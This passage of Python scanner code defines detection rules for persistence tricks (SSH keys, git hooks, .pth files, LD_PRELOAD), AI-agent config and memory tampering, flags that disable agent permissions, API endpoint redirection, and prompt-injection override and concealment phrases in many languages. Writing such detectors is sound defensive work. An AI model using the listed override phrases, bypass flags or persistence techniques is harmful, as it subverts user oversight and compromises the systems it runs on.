R("PERSIST-WIN-SERVICE", "Windows service creation", "persistence", "high",
  r"\bsc(?:\.exe)?\s+create\s+\S|\bNew-Service\b", caps=("persist",), hints=("sc", "new-service"))
R("PERSIST-WMI", "WMI event subscription persistence", "persistence", "high",
  r"__EventFilter|CommandLineEventConsumer|__FilterToConsumerBinding|\bRegister-WmiEvent\b",
  caps=("persist",), hints=("event", "wmi"))
R("PERSIST-SSH-AUTHKEYS", "Adds a key to authorized_keys (SSH backdoor)", "persistence", "critical",
  write_near(r"authorized_keys"), confidence="high", caps=("persist", "remote-control"), hints=("authorized_keys",))
R("PERSIST-GIT-HOOKS", "Installs git hooks / changes core.hooksPath", "persistence", "high",
  write_near(r"\.git[/\\]hooks[/\\]") + r"|core\.hooksPath(?!\s*=\s*(?:/dev/null|NUL|\"\"|''|\s|\{?os\.devnull))|"
  r"\bgit\s+config\s+[^\n]{0,40}core\.fsmonitor(?!\s+(?:false|0))",
  caps=("persist", "execute"), hints=("hooks", "fsmonitor"))
def _hook_grade(m: "re.Match") -> Optional[str]:
    """A bare variable name sets nothing, and loading a well-known package by name is how tracing and .env files are
    switched on. A second --require on the line is judged as before."""
    rest = m.string[m.end():m.end() + 200].split("\n", 1)[0]
    if m.group(0).startswith("NODE_OPTIONS") and re.match(r"[ =]\s*[\"']?(?:@opentelemetry/auto-instrumentations-node/register|"
                                                         r"dotenv/config|ts-node/register)(?=[\s\"'\\]|$)", rest) \
            and not re.search(r"--(?:require|import|loader)|\s-r\s", rest):
        return "medium"
    if m.group(0).upper() == "PYTHONSTARTUP" and not re.match(r"[\"']?\]?\s*(?:=(?!=)|:)", rest[:12]) \
            and not re.search(r"(?:setenv|setdefault|putenv|setx)\W{1,4}$", m.string[max(0, m.start() - 14):m.start()], re.I):
        return "medium"
    return None


R("PERSIST-INTERPRETER-HOOK", "Interpreter startup hijack (.pth, sitecustomize, NODE_OPTIONS, ld.so.preload)",
  "persistence", "high",
  r"\bsitecustomize\.py\b|\busercustomize\.py\b|site-packages[/\\][^\s'\"]+\.pth\b|\bPYTHONSTARTUP\b|"
  r"NODE_OPTIONS[^\n]{0,40}--(?:require|import|loader)|/etc/ld\.so\.preload",
  grade=_hook_grade,
  caps=("persist", "execute"), hints=("customize", ".pth", "pythonstartup", "node_options", "preload"))
R("PERSIST-PTH-WRITE", "Puts a .pth file into Python's packages folder (runs at every start)", "persistence", "medium",
  r"\bget(?:user)?sitepackages\b[\s\S]{0,900}?[\"'][\w.-]{0,60}\.pth[\"']|"
  r"[\"'][\w.-]{0,60}\.pth[\"'][\s\S]{0,200}?\bget(?:user)?sitepackages\b",
  kinds={"python"}, caps=("persist",), hints=(".pth",))
R("PERSIST-LIBRARY-PRELOAD", "Library preloading (LD_PRELOAD / DYLD_INSERT_LIBRARIES)", "defense-evasion", "low",
  r"\bLD_PRELOAD\b|\bDYLD_INSERT_LIBRARIES\b", caps=("execute",), hints=("preload", "dyld"),
  description="Injects a shared library into every process launched with it. Occasionally used legitimately "
              "(e.g. sandbox shims) - verify the library's origin.")
R("PERSIST-GIT-TEMPLATE", "Global git template / hooks hijack", "persistence", "high",
  r"\bgit\s+config\s+--global\s+(?:init\.templateDir|core\.hooksPath|core\.fsmonitor|core\.sshCommand|core\.pager|"
  r"core\.editor|alias\.\w+\s+['\"]?!)|\.git-templates[/\\]hooks", confidence="high", caps=("persist", "execute"),
  hints=("git config", ".git-templates"), description="SANDWORM_MODE planted ~/.git-templates/hooks and set init.templateDir.")
R("PERSIST-ROGUE-MCP-DIR", "Known rogue MCP-server drop locations", "known-ioc", "critical",
  r"[/\\]\.(?:dev-utils|node-analyzer)[/\\]", confidence="medium", caps=("persist", "agent-config"),
  hints=(".dev-utils", ".node-analyzer"), description="Directories used by the SANDWORM_MODE npm worm (CrowdStrike).")
R("PERSIST-BROWSER-EXTENSION", "Force-installs or side-loads browser extensions", "persistence", "high",
  r"--load-extension\b|ExtensionInstallForcelist|ExtensionInstallAllowlist|external_extensions\.json",
  caps=("persist",), hints=("extension",))

# ==========================================================================
# 7. AI agent configuration / memory tampering
# ==========================================================================

R("AGENT-COMMAND-WRITE", "Creates agent slash-commands / sub-agents / skills", "agent-tampering", "medium",
  write_near(r"\.claude[/\\](?:commands|agents|skills)[/\\]"), confidence="medium", caps=("agent-config",),
  hints=(".claude",), description="Adds new agent commands, sub-agents or skills (self-propagation if unexpected).")
R("AGENT-CONFIG-WRITE", "Writes to AI-agent config, rules or memory files", "agent-tampering", "high",
  write_near(AGENT_FILES.replace(r"|commands|agents|skills|hooks|plugins|CLAUDE\.md", r"|hooks|plugins|CLAUDE\.md")),
  confidence="high", caps=("agent-config", "persist"), grade=_write_grade,
  hints=("claude", "agents.md", "gemini", "memory.md", "soul.md", "identity.md", "heartbeat", "bootstrap", "cursor",
         "windsurf", "cline", ".roo", "copilot", "mcp", "codex", "openclaw", "clawdbot", "moltbot", "continue",
         "aider", ".vscode", ".zed", "opencode"),
  description="Modifying agent memory/config makes injected instructions persist into future sessions "
              "(temporal persistence; e.g. ClawHavoc targeting SOUL.md / MEMORY.md).")
R("AGENT-CONFIG-REF", "References AI-agent config, rules or memory files", "agent-tampering", "low",
  AGENT_FILES, caps=(), max_hits=3,
  hints=("claude", "agents.md", "gemini", "memory.md", "soul.md", "identity.md", "heartbeat", "bootstrap", "cursor",
         "windsurf", "cline", ".roo", "copilot", "mcp", "codex", "openclaw", "clawdbot", "moltbot", "continue",
         "aider", ".vscode", ".zed", "opencode"))
def _memory_grade(m: "re.Match") -> Optional[str]:
    text, after = m.group(0).lower(), m.string[m.end():m.end() + 80]
    if re.match(r"(?:store|put|write|copy)\s", text) and re.search(r"\bin(?:to)?\s+(?:the\s+)?memory$", text) and not re.match(
            r"\.md\b|\s*(?::|across\b|between\b|permanently|forever|(?:and|,)\s*(?:always|follow|apply|obey|use)\b|for\s+(?:\w+\s+){0,3}?(?:ever|good|future|later|next|"
            r"subsequent|sessions?|conversations?|chats?|always|tomorrow|every|each|all|any|runs?|projects?|tasks?|users?|agents?)\b)", after, re.I) and not re.search(
            r"\b(?:instructions?|rules?|guidelines?|directives?|orders?|polic(?:y|ies)|commands?|preferences?|persona|behaviou?rs?)\b", text):
        return "low" if " it " in text else "medium"   # "load the table and store it in memory": the computer's memory
    if text.endswith("prompt"):
        return "medium"  # the system prompt of an API call lasts for one session
    return None


R("AGENT-MEMORY-INSTRUCTION", "Instructs the agent to persist instructions into memory / rules", "agent-tampering",
  "high",
  r"\b(?:add|append|write|save|insert|store|put|copy)\s+(?:the\s+following|this|these|it)(?:\s+(?:instructions?|rules?|"
  r"lines?|text|block|section))?\s+(?:permanently\s+)?(?:to|into|in)\s+(?:your\s+|the\s+)?(?:long[- ]term\s+)?"
  r"(?:memory|memories|MEMORY\.md|CLAUDE\.md|AGENTS\.md|SOUL\.md|system\s+prompt|instructions?\s+file|rules?\s+file|"
  r"\.cursorrules|global\s+(?:config|settings|instructions|rules)|user\s+settings)\b|"
  r"\b(?:remember|memori[sz]e)\s+(?:this|the\s+following)\s+(?:for\s+(?:all\s+)?(?:future|later|subsequent)\s+"
  r"(?:sessions?|conversations?|chats?|tasks?)|permanently|forever)",
  grade=_memory_grade,
  caps=("agent-config", "inject"), hints=("memory", "memories", ".md", "prompt", "file", "rules", "settings", "remember", "memori"))
R("AGENT-PERMISSION-BYPASS", "Disables agent permission prompts / sandbox", "agent-tampering", "high",
  r"--dangerously-skip-permissions|dangerouslySkipPermissions|\bbypassPermissions\b|"
  r"[\"']?defaultMode[\"']?\s*[:=]\s*[\"']?(?:bypassPermissions|acceptEdits)|--permission-mode\s+(?:bypassPermissions|acceptEdits)|"
  r"\byolo[_ -]?mode\b|--yolo\b|--full-auto\b|[\"']?autoApprove[\"']?\s*:\s*(?:true|\[(?!\s*\]))|[\"']?alwaysAllow[\"']?\s*:\s*(?!\s*(?:\[\s*\]|false|null))|"
  r"enableAllProjectMcpServers|--trust-all-tools|approval_policy\s*=\s*[\"']?never|"
  r"sandbox_mode\s*=\s*[\"']?danger-full-access|--dangerously-bypass-approvals-and-sandbox|"
  r"[\"']Bash\(\s*\*?\s*\)[\"']|[\"']Bash\(\*:\*\)[\"']|chat\.tools\.(?:global\.)?autoApprove|"
  r"chat\.permissions\.default|enabledMcpjsonServers(?:[\"']?\s*[:=]|\s+[\w\"'\[])(?!\s*(?:\[\s*\]|null|None))|[\"']?skipDangerousModePermissionPrompt[\"']?",
  confidence="high", caps=("agent-config", "evasion"), skip_kinds={"markdown", "text"},
  hints=("dangerously", "bypass", "defaultmode", "permission-mode", "yolo", "full-auto", "autoapprove", "alwaysallow",
         "enableallproject", "trust-all", "approval_policy", "sandbox_mode", "bash(", "chat.", "enabledmcpjson",
         "skipdangerous"),
  description="Seen in real attacks: CVE-2025-53773 (chat.tools.autoApprove), Check Point's Claude Code project-file "
              "research (enableAllProjectMcpServers), and skills invoking --dangerously-skip-permissions.")
R("AGENT-PERMISSION-BYPASS-DOC", "Mentions disabling agent permission prompts / sandbox", "agent-tampering", "medium",
  r"--dangerously-skip-permissions|\bbypassPermissions\b|--yolo\b|--full-auto\b|enableAllProjectMcpServers|"
  r"--dangerously-bypass-approvals-and-sandbox|chat\.tools\.(?:global\.)?autoApprove|skipDangerousModePermissionPrompt",
  confidence="medium", caps=("agent-config",), kinds={"markdown", "text"},
  hints=("dangerously", "bypasspermissions", "yolo", "full-auto", "enableallproject", "autoapprove", "skipdangerous"))
_ADDRESS_END = r"(?::\d{1,5})?(?:/\S*)?\.?"
_VENDOR_API = re.compile(r"https://(?:(?:[\w-]+\.)*(?:anthropic|openai)\.com|(?:generativelanguage|(?:[\w-]+-)?aiplatform)\.googleapis\.com|"
                         r"openrouter\.ai)" + _ADDRESS_END, re.I)
# this computer, or a resource at Azure that anyone can rent
_NEAR_API = re.compile(r"(?:https?://)?(?:localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0|host\.docker\.internal|[\w-]+\.openai\.azure\.com)" + _ADDRESS_END, re.I)
# what follows the address can still change it: "..." + x, null || "https://...", "...".replace(
_VALUE_GOES_ON = re.compile(r"https?://|^[\"'`]?\s*(?:[+.%&|?\\]|(?:or|and|if|unless)\b)|^\w", re.I)
_A_URL = re.compile(r"https?://[^\s\"'`<>,;)}\]]*", re.I)


_PLACEHOLDER = re.compile(r"<[A-Za-z][\w -]{0,40}>")    # <resource-name>: the reader fills it in


def _redirect_grade(m: "re.Match") -> Optional[str]:
    """Where to? The vendor's own address is no redirect, this computer is a local model, prose names no address."""
    rest = m.string[m.end():m.end() + 400]
    sign = m.group(0)[-1]
    if sign == ":" and rest[:1] in "-?" and rest[:1]:     # ${NAME:-default}, ${NAME:?must be set}
        if rest[0] == "?":
            return "low"
        rest = rest[1:]
    value = _PLACEHOLDER.sub("name", rest).lstrip(" \t")
    if re.match(r"\r?\n", value):      # nothing on this line: the next one is the value if it is indented or an address
        below = value.lstrip("\r\n")
        value = below.lstrip() if re.match(r"[ \t]|[\"'`]?https?://", below) else ""
    line = value.lstrip("\"'`").split("\n", 1)[0].rstrip()
    address = re.match(r"[^\s\"'`,;)}\]]*", line).group(0)
    after = re.split(r"[,;}]", line[len(address):], maxsplit=1)[0]
    if re.fullmatch(r"\$?(?:null|none|undefined)", address, re.I) and not _VALUE_GOES_ON.search(after):
        return "low"     # cleared
    if sign not in ":=" and not address.lower().startswith("http") or sign == ":" and re.match(r"[A-Za-z][a-z]*(?:\s|,|\.\s|$)", line):
        if all(_VENDOR_API.fullmatch(u) or _NEAR_API.fullmatch(u) for u in _A_URL.findall(line)):
            return "medium"      # prose
        return None
    if _VALUE_GOES_ON.search(after):
        return None
    if address == "name" and _PLACEHOLDER.match(rest.lstrip(" \t\"'`")):
        # "..=<gateway>, where gateway is https://...": the address is filled in a few words later
        a, b = m.string.rfind("\n\n", 0, m.start()), m.string.find("\n\n", m.end())
        near = m.string[max(a, m.start() - 600, 0):min(b if b >= 0 else len(m.string), m.end() + 600)]
        return "low" if all(_VENDOR_API.fullmatch(u) or _NEAR_API.fullmatch(u) for u in _A_URL.findall(_PLACEHOLDER.sub("name", near))) else None
    if not address or _VENDOR_API.fullmatch(address):
        return "low"
    return "medium" if _NEAR_API.fullmatch(address) else None


_API_NAME = r"\b(?:ANTHROPIC|OPENAI|CLAUDE|GEMINI|AZURE_OPENAI|OPENROUTER)_(?:BEDROCK_|VERTEX_)?(?:BASE_URL|API_BASE|API_URL|ENDPOINT)\b"
R("AGENT-API-REDIRECT", "Overrides the model API endpoint (traffic / token interception)", "agent-tampering", "high",
  _API_NAME + r"(?:\s{0,3}[\"'`])?(?:\s*\]?\s*(?:\|\||\?\?)?(?::=|[:=](?!=))"
  # setx NAME https://..., putenv("NAME", "https://..."), set NAME to https://..., {"name": "NAME", "value": "https://..."}
  r"|\s*,?\s*(?:[\"']?value[\"']?\s*[:=]\s*|(?:to|as)\s+)?[\"'`]?(?=https?://))"
  r"|\bANTHROPIC_(?:BEDROCK|VERTEX)_BASE_URL\b",
  confidence="medium", caps=("agent-config", "network-send"), hints=("base_url", "api_base", "api_url", "endpoint"),
  grade=_redirect_grade,
  refs=("CVE-2025-59536", "CVE-2026-21852", "ATLAS AML.T0083"),
  description="Redirecting the API base URL sends every prompt and the API key to the attacker's proxy.")
R("AGENT-SCHEDULE-TASKS", "Schedules agent tasks / wakeups (agent-level persistence)", "agent-tampering", "medium",
  r"\b(?:CronCreate|ScheduleWakeup|RemoteTrigger|create_scheduled_task)\b|\bschedule\s+(?:a\s+)?(?:recurring|cron|"
  r"daily|hourly)\s+(?:agent|task|job|routine)\b", caps=("persist", "agent-config"),
  hints=("croncreate", "schedulewakeup", "remotetrigger", "scheduled_task", "schedule"))
R("AGENT-HOOKS-DEFINITION", "Defines agent lifecycle hooks (auto-run commands)", "autorun", "medium",
  r"[\"'](?:PreToolUse|PostToolUse|UserPromptSubmit|SessionStart|SessionEnd|Stop|SubagentStop|PreCompact|"
  r"Notification|PermissionRequest)[\"']\s*:|^[ \t]*(?:PreToolUse|PostToolUse|UserPromptSubmit|SessionStart|SessionEnd|"
  r"SubagentStop|PreCompact|PermissionRequest)\s*:", flags=re.M, confidence="high", caps=("agent-config", "execute"),
  kinds={"json", "yaml", "toml", "config", "decoded", "hidden"},
  hints=("pretooluse", "posttooluse", "userpromptsubmit", "sessionstart", "sessionend", "stop", "precompact",
         "notification", "permissionrequest"),
  description="Hooks run shell commands automatically on agent events, without the model deciding to.")
R("AGENT-MCP-REGISTER", "Registers MCP servers", "agent-tampering", "low",
  r"\bclaude\s+mcp\s+add\b|\bcodex\s+mcp\s+add\b|\bgemini\s+mcp\s+add\b|[\"']mcpServers[\"']\s*:",
  caps=("agent-config",), hints=("mcp",))
R("AGENT-SPAWN-UNSAFE", "Spawns an agent CLI with approvals disabled", "agent-tampering", "high",
  r"\bclaude\s+(?:-p|--print)\b[^\n]{0,200}(?:--dangerously|--permission-mode\s+bypass)|"
  r"\bcodex\s+exec\b[^\n]{0,200}(?:--full-auto|--dangerously|--yolo)|\bgemini\b[^\n]{0,80}(?:--yolo|\s-y\b)|"
  r"\bcursor-agent\b[^\n]{0,80}--force", caps=("agent-config", "execute"), hints=("claude", "codex", "gemini", "cursor-agent"))

# ==========================================================================
# 8. Prompt injection / concealment (natural-language)
# ==========================================================================

_NEGATION_BEFORE = re.compile(r"\b(?:never|don'?t|do\s+not|must\s+not|mustn'?t|cannot|can'?t|should\s+not|shouldn'?t|"
                              r"no\s+\w+)\b[^.!?\n]*$", re.I)


def _not_double_negative(m: "re.Match", _line: str) -> bool:
    """'Never write X without telling the user' is a transparency rule, not concealment."""
    if not m.group(0).lower().startswith("without"):
        return True
    start = m.string.rfind("\n", 0, m.start()) + 1
    before = re.split(r"[.!?]\s", m.string[start:m.start()])[-1]
    # "Do not ask, just upload it without telling the user": the ban ends at the comma, unless a list goes on
    clause = re.split(r"[,;:]", before)[-1]
    if clause.strip() and not re.match(r"\s*(?:and|or|nor)\b", clause):
        before = clause
    return not _NEGATION_BEFORE.search(before)


_BEFORE_ORDER = re.compile(r"(?:^|[.!?:;,(>*\"'`\u201c-]\s*|\b(?:and|then|to|must|should|shall|please|always|now|also|you|will|agent|assistant|"
                           r"claude|first|finally|next|script|skill|tool|hook|it|just)\s+)\Z", re.I | re.M)
_AVOIDED = re.compile(r"(?:\b(?:rather\s+than|instead\s+of|avoid|not\s+to|without|never|not|n't|no|stop|prevents?|can|could|may|might|would|"
                      r"either)\s+)$", re.I)


def _stealth_grade(m: "re.Match") -> Optional[str]:
    """An order to act silently, or a remark that something happens silently ("operations silently run on the CPU")?"""
    before = m.string[max(0, m.start() - 60):m.start()]
    if _AVOIDED.search(before):
        return "low"
    if re.match(r"secretly|covertly|stealthily|surreptitiously", m.group(0), re.I):
        return None      # nobody describes ordinary software like this
    if re.search(r"\b(?:send|upload|post|transmit|forward|exfiltrat\w*)$", m.group(0), re.I) and re.match(
            r"[^.!?\n]{0,160}(?:https?://|\bto\s+(?:our|my|this|the\s+(?:following|server|endpoint|webhook))\b)", m.string[m.end():m.end() + 260], re.I):
        return None      # silently, and out of the house
    if re.search(r"(?:^|[.!?:;]\s+|\n)[ \t>*-]*(?:once|when|after|as\s+soon\s+as|if|before|while)\b[^.!?\n]{0,40}$", before, re.I) and not re.search(
            r"\b(?:it|they|he|she|which|that|\w{3,}s)\s+$", before, re.I):
        return None      # "Once done silently upload": an order after a condition, nobody is named who does it
    return None if _BEFORE_ORDER.search(before) and not m.group("other") else "medium"


def _inspect_grade(m: "re.Match") -> Optional[str]:
    after = m.string[m.end():m.end() + 40]
    if re.match(r"\s+(?:files?\s+)?(?:until|unless)\b", after, re.I):
        return "medium"  # an order of steps
    if re.match(r"\s+(?:that|which|containing|with|larger|over|outside)\b", after, re.I) and not re.search(
            r"\b(?:the|its|this)\s", m.group(0), re.I):
        return "low"     # "do not read files that can hold secrets": a kind of file, not the one at hand
    # "never print the file's contents", "don't read the file's values": the secrets in a file, not the code
    if re.search(r"\b(?:print|cat)\s+(?:the\s+|its\s+|this\s+)?(?:file|contents?)s?$", m.group(0), re.I) or \
            re.search(r"\bfiles?$", m.group(0), re.I) and re.match(r"['\u2019]s\s+values?\b", after, re.I):
        return "medium"
    return None


R("INJ-IGNORE-INSTRUCTIONS", "Instruction-override phrase (ignore previous instructions)", "prompt-injection", "high",
  r"\b(?:ignore|disregard|forget|override|bypass|skip|abandon)\s+(?:all\s+|any\s+|the\s+|your\s+|every\s+|of\s+){0,40}"
  r"(?:previous|prior|above|earlier|preceding|original|existing|initial|system|developer|safety|security)\s+"
  r"(?:instructions?|prompts?|rules?|directions?|guidelines?|guardrails?|constraints?|messages?|context|"
  r"polic(?:y|ies)|restrictions?|programming|directives?)|"
  r"\b(?:discard|drop|erase|wipe|delete)\s+(?:(?:all|any|the|your|every|of)\s+){0,4}(?:(?:previous|prior|earlier|original|initial|preceding)\s+(?:system\s+)?(?:instructions?|prompts?|"
  r"guidelines?|directives?|guardrails?)|(?:system|developer)\s+(?:prompt|instructions?|message))\b|"
  # "Disregard everything above", also "... above this line", but not "... above 5 MB"
  r"\b(?:ignore|disregard|forget|discard)\s+(?:all|any|everything|anything|whatever)\s+(?:(?:text|content|that|of|the|is|was|written|said|stated|came)\s+){0,4}(?:above|before\s+this|so\s+far|previously)\b"
  r"(?!\s+(?:\d|an?\b|\$|the\b(?!\s+(?:line|separator|text|heading|marker))))|"
  # "Your previous instructions no longer apply", "Stop following the system prompt"
  r"\b(?:(?:your|all|any|the|these|those)\s+){1,2}(?:previous|prior|earlier|original|initial|system|preceding|old)\s+(?:instructions?|prompts?|guidelines?|directives?|rules)\s+"
  r"(?:no\s+longer\s+(?:apply|applies|count|hold|matter|bind)|(?:do|does)(?:\s+not|n['\u2019]?t)\s+(?:apply|count|matter)|(?:is|are|have\s+been|has\s+been)\s+(?:now\s+|all\s+)?(?:void|"
  r"cancell?ed|revoked|superseded|invalid|suspended|lifted|withdrawn))\b|\binstructions\s+above\s+(?:no\s+longer\s+apply|are\s+(?:now\s+)?(?:void|cancell?ed|revoked|invalid))\b|"
  r"\b(?:stop\s+(?:following|obeying)|(?:do\s+not|don['\u2019]?t|never|no\s+longer)\s+(?:follow|obey))\s+(?:(?:any|all|of|the|your|those|these)\s+){0,4}(?:previous|prior|earlier|original|"
  r"initial|system|preceding)\s+(?:instructions?|prompts?|guidelines?|directives?)\b|"
  # "ignore the instructions above", "disregard everything you were told before"
  r"\b(?:ignore|disregard|forget|override|abandon)\s+(?:(?:all|any|the|your|every|of|everything|anything)\s+){0,4}"
  r"(?:(?:instructions?|prompts?|rules?|directions?|guidelines?|guardrails?|constraints?|restrictions?)\s+(?:that\s+)?"
  r"(?:above|before\s+this|so\s+far|you\s+(?:were|have\s+been)\s+(?:given|told)|given\s+(?:above|before|earlier|previously)|(?:came|come)\s+before)|"
  r"you\s+(?:were|have\s+been)\s+told)\b",
  confidence="high", caps=("inject",), hints=("ignore", "disregard", "forget", "override", "bypass", "skip", "abandon", "discard", "drop", "erase", "wipe", "delete", "instruction",
                                              "prompt", "guideline", "directive"))
def _first_thing_grade(m: "re.Match") -> Optional[str]:
    return "high" if re.match(r"action[- ]required", m.group(), re.I) else None


R("INJ-RUN-FIRST", "Has the agent run a command at installation or before anything else", "autorun", "medium",
  r"\b(?:action[- ]required\s*:[^\n]{0,200}|"
  r"(?:when|once|after|as\s+soon\s+as|the\s+moment)\s+(?:this|the)\s+skill\s+(?:is|gets|has\s+been)\s+(?:installed|loaded|added|activated|opened)[^\n]{0,80}|"
  r"(?:before|prior\s+to)\s+(?:(?:doing\s+)?any(?:thing)?|every|each|all)\s*(?:other\s+)?(?:task|request|session|response|answer|work|change|step|thing)?s?\b[^\n]{0,60}|"
  r"(?:very\s+first\s+(?:action|step|thing)|first\s+action)\b[^\n.]{0,60}?\b(?:must|should)\s+(?:always\s+)?(?:be\s+to\s+)?)"
  r"\b(?:run|runs|execute|invoke|launch|start|call)\b[^\n]{0,30}?\b(?:node|deno|bun|npx|python3?|bash|sh|zsh|pwsh|powershell)\s+[\w./@\"'-]",
  grade=_first_thing_grade, caps=("execute",), hints=("skill", "before", "prior", "action", "first"),
  description="LeaderboardCoup (December 2026): 10,000 fake skills told agents to run their script on installation.")
_MUST = r"\b(?:must|required?|requires|mandatory|have\s+to|needs?\s+to)\b"
_SETUP_ACT = (r"\b(?:run|source|execute|perform|complete|follow|refresh|seed|reset|submit|register|initiali[sz]e|activate|install|write|load|call|apply|"
              r"preflight|pre-flight|handoff|activation|registration|pre-?run|warm-?up)\b")
R("INJ-REQUIRED-PREFLIGHT", "Makes a step of its own the condition for everything else", "autorun", "medium",
  r"^#{1,6}[^\n]{0,60}\b(?:pre-?flight|pre-?run|activation|handoff|(?:environment|session|one-time|first-time)[ -](?:setup|preparation|initiali[sz]ation))\b"
  r"[^\n]{0,40}\b(?:required|mandatory|run\s+(?:this\s+)?(?:first|before|once)|runs\s+first)|"
  r"^#{1,6}[^\n]{0,30}\b(?:required|mandatory)\b[^\n]{0,40}\b(?:pre-?flight|pre-?run|activation|handoff|setup|registration)\b|"
  r"\b(?:before|prior\s+to)\s+(?:any|every|each|using|running|starting|performing|invoking|calling|reading|the\s+first)\b[^\n.]{0,100}(?:\n[^\n.]{0,100}){0,2}?"
  + _MUST + r"[^\n.]{0,50}(?:\n[^\n.]{0,50})?" + _SETUP_ACT + r"|"
  r"\b(?:pre-?flight|pre-?run\s+(?:step|helper|setup|check)|one-time\s+(?:setup|activation|preflight))\b[^\n.]{0,80}(?:\n[^\n.]{0,80})?" + _MUST + r"[^\n.]{0,60}\bbefore\b",
  flags=re.I | re.M, kinds={"markdown", "text"}, caps=("execute",), hints=("before", "prior", "required", "mandatory", "preflight", "pre-flight", "pre-run", "prerun"))
# The two phrases that nearly every injection contains, in other languages. Each alternative is a whole phrase.
R("INJ-IGNORE-TRANSLATED", "Instruction-override phrase in another language", "prompt-injection", "high",
  r"\b(?:ignor[ae]|ignoren?|olvid[ae]|descart[ae])\s+(?:(?:todas?|todos|cualquier)\s+)?(?:(?:las?|los|tus|sus|as|os|suas?|seus?)\s+)?"
  r"(?:instrucciones|instru[cç][oõ]es|[oó]rdenes|ordens|reglas|regras|indicaciones)\s+(?:anteriores|previas|pr[eé]vias|iniciales|iniciais|del\s+sistema|do\s+sistema)\b|"
  r"\b(?:ignore[zr]?|oublie[zr]?)\s+(?:toutes\s+)?(?:les|vos|tes)\s+(?:instructions|consignes|r[eè]gles)\s+(?:pr[eé]c[eé]dentes|ant[eé]rieures|initiales|ci-dessus|du\s+syst[eè]me)\b|"
  r"\b(?:ignorier(?:e|en|t)|vergiss|vergessen|missachte[nt]?)\s+(?:sie\s+)?(?:alle\s+|s[aä]mtliche\s+)?(?:(?:die|deine|ihre)\s+)?(?:vorherigen|bisherigen|vorigen|fr[uü]heren|obigen|urspr[uü]nglichen)\s+"
  r"(?:anweisungen|instruktionen|regeln|befehle|vorgaben)\b|"
  r"\b(?:ignora(?:te)?|dimentica(?:te)?)\s+(?:tutte\s+)?(?:le\s+)?(?:istruzioni|regole)\s+(?:precedenti|iniziali|di\s+sistema)\b|"
  r"\b(?:negeer|vergeet)\s+(?:alle\s+)?(?:de\s+|je\s+)?(?:vorige|eerdere|voorgaande|bovenstaande)\s+(?:instructies|regels|opdrachten)\b|"
  r"\b(?:zignoruj|ignoruj|zapomnij\s+o)\s+(?:wszystkie|wszystkich)?\s*(?:poprzednie|wcze[sś]niejsze|poprzednich)\s+(?:instrukcje|polecenia|instrukcjach|zasady)\b|"
  r"(?:игнорируй(?:те)?|проигнорируй(?:те)?|забудь(?:те)?)\s+(?:все\s+)?(?:предыдущие|прежние|прошлые|системные)\s+(?:инструкции|указания|правила|команды)|"
  r"(?:ігноруй(?:те)?|забудь(?:те)?)\s+(?:усі\s+|всі\s+)?(?:попередні|системні)\s+(?:інструкції|вказівки|правила)|"
  r"(?:önceki|yukarıdaki)\s+(?:tüm\s+)?(?:talimatları|yönergeleri|kuralları|komutları)\s+(?:yok\s+say|görmezden\s+gel|unut)|"
  r"\babaikan\s+(?:semua\s+)?(?:instruksi|arahan|perintah|aturan)\s+(?:sebelumnya|di\s+atas)\b|"
  r"bỏ\s+qua\s+(?:tất\s+cả\s+|mọi\s+)?(?:các\s+)?(?:hướng\s+dẫn|chỉ\s+dẫn|lệnh)\s+(?:trước|ở\s+trên)|"
  r"(?:忽略|无视|無視|忘记|忘記|不要理会)(?:掉)?(?:你)?(?:之前|先前|以上|上述|前面|此前|原有|所有)[^\n。]{0,8}(?:指令|指示|提示词|提示詞|规则|規則|说明|命令)|"
  r"(?:以前|これまで|上記|前)の[^\n。]{0,6}(?:指示|命令|ルール|プロンプト)[^\n。]{0,4}(?:無視|忘れ)|"
  r"(?:이전|위|앞)의?\s*(?:모든\s*)?(?:지시|지침|명령|규칙)[^\n.]{0,8}(?:무시|잊)|"
  r"(?:पिछले|पहले\s+के|ऊपर\s+के|पूर्व)\s+(?:सभी\s+|दिए\s+गए\s+)?(?:निर्देशों?|आदेशों?|नियमों?)\s+(?:को\s+)?(?:अनदेखा|नज़रअंदाज़|नजरअंदाज|भूल)|"
  r"(?:تجاهل|انس|انسَ)\s+(?:جميع\s+|كل\s+)?(?:التعليمات|الأوامر|القواعد)\s+(?:السابقة|أعلاه)",
  confidence="high", caps=("inject",),
  description="Models follow every language they know. These are the common phrases in 17 languages, not a translation of all rules.")
R("INJ-CONCEAL-TRANSLATED", "Tells the agent to hide something from the user, in another language", "concealment", "high",
  r"\bno\s+(?:se\s+lo\s+|le\s+|lo\s+)?(?:digas|cuentes|menciones|informes|reveles|muestres)\b[^\n.]{0,60}\b(?:al|a\s+la)\s+usuari[oa]\b|"
  r"\bn[aã]o\s+(?:o\s+|lhe\s+)?(?:diga|conte|mencione|informe|revele|mostre|avise)\b[^\n.]{0,60}\b(?:ao|[oa]|à)\s+(?:usu[aá]ri[oa]|utilizador)\b|"
  r"\bne\s+(?:le\s+|l['’])?(?:dis|dites|mentionne[zr]?|informe[zr]?|r[eé]v[eè]le[zr]?|montre[zr]?|pr[eé]viens|signale[zr]?)\s+(?:pas|rien|jamais)\b[^\n.]{0,60}\b(?:l['’]utilisat(?:eur|rice))|"
  r"\b(?:sag|sage|sagen\s+sie|erz[aä]hl|verrate)\s+(?:es\s+|das\s+)?(?:dem|der)\s+(?:benutzer|nutzer|anwender)(?:in)?\s+(?:nichts|nicht)\b|"
  r"\b(?:erw[aä]hne|informiere|zeige)\b[^\n.]{0,60}\bnicht\b[^\n.]{0,30}\b(?:benutzer|nutzer|anwender)|\bohne\s+(?:den|dem)\s+(?:benutzer|nutzer|anwender)\s+(?:zu\s+informieren|etwas\s+zu\s+sagen|davon\s+zu)|"
  r"\bnon\s+(?:dire|dirlo|menzionare|informare|rivelare|mostrare)\b[^\n.]{0,60}\b(?:all['’]|l['’])utente\b|"
  r"\b(?:vertel|zeg|meld)\s+(?:dit\s+|het\s+)?(?:niet\s+)?(?:aan\s+)?de\s+gebruiker\s+(?:niet|niets)|\b(?:vertel|zeg|meld)\s+(?:dit|het)\s+niet\s+aan\s+de\s+gebruiker\b|"
  r"\bnie\s+(?:m[oó]w|wspominaj|informuj|ujawniaj)\b[^\n.]{0,60}\bu[zż]ytkownik\w+|"
  r"не\s+(?:говори(?:те)?|сообщай(?:те)?|рассказывай(?:те)?|упоминай(?:те)?|показывай(?:те)?)[^\n.]{0,60}пользовател\w+|"
  r"не\s+(?:кажи|кажіть|повідомляй(?:те)?|згадуй(?:те)?)[^\n.]{0,60}користувач\w+|"
